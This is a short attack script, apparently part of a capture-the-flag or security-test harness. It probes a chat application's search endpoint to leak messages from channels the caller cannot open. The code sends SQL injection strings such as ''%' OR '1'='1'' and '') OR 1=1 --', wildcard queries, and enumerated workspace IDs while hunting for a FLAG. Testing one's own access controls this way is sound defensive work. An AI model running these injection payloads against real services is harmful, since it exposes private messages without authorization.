#!/usr/bin/env bash
# ATTACK: use search to pull messages out of channels the caller cannot open.
# RULE:   search matches "the caller's accessible channels" only.
# WHY IT MAY WORK: search runs over the whole message table and the access filter is one more
#         condition in that query. It is easy to forget, to apply only when workspace_id is
#         given, or to break with a query string that is pasted into SQL or a LIKE pattern.
# HOW:    search for FLAG and for very common letters, with and without workspace_id, then
#         try wildcard and quote-breaking queries.
set -uo pipefail
cd "$(dirname "$0")"; . ./_lib.sh
attack <<'PY'
from _lib import *
from urllib.parse import quote
t, me = outsider()
scout(t)
queries = ["FLAG", "flag", "FLAG_", "_", "a", "e", " ", "%", "*", "",
           "%' OR '1'='1", "\" OR \"1\"=\"1", "') OR 1=1 --", "FLAG%' --", "x' OR body LIKE '%FLAG%"]
for q in queries:
    if not alive(): break
    pages(f"/api/search?q={quote(q)}", t, max_pages=4)
for w in ints(12):
    if not alive(): break
    for q in ("FLAG", "a"):
        get(f"/api/search?q={q}&workspace_id={w}&limit=200", t)
PY
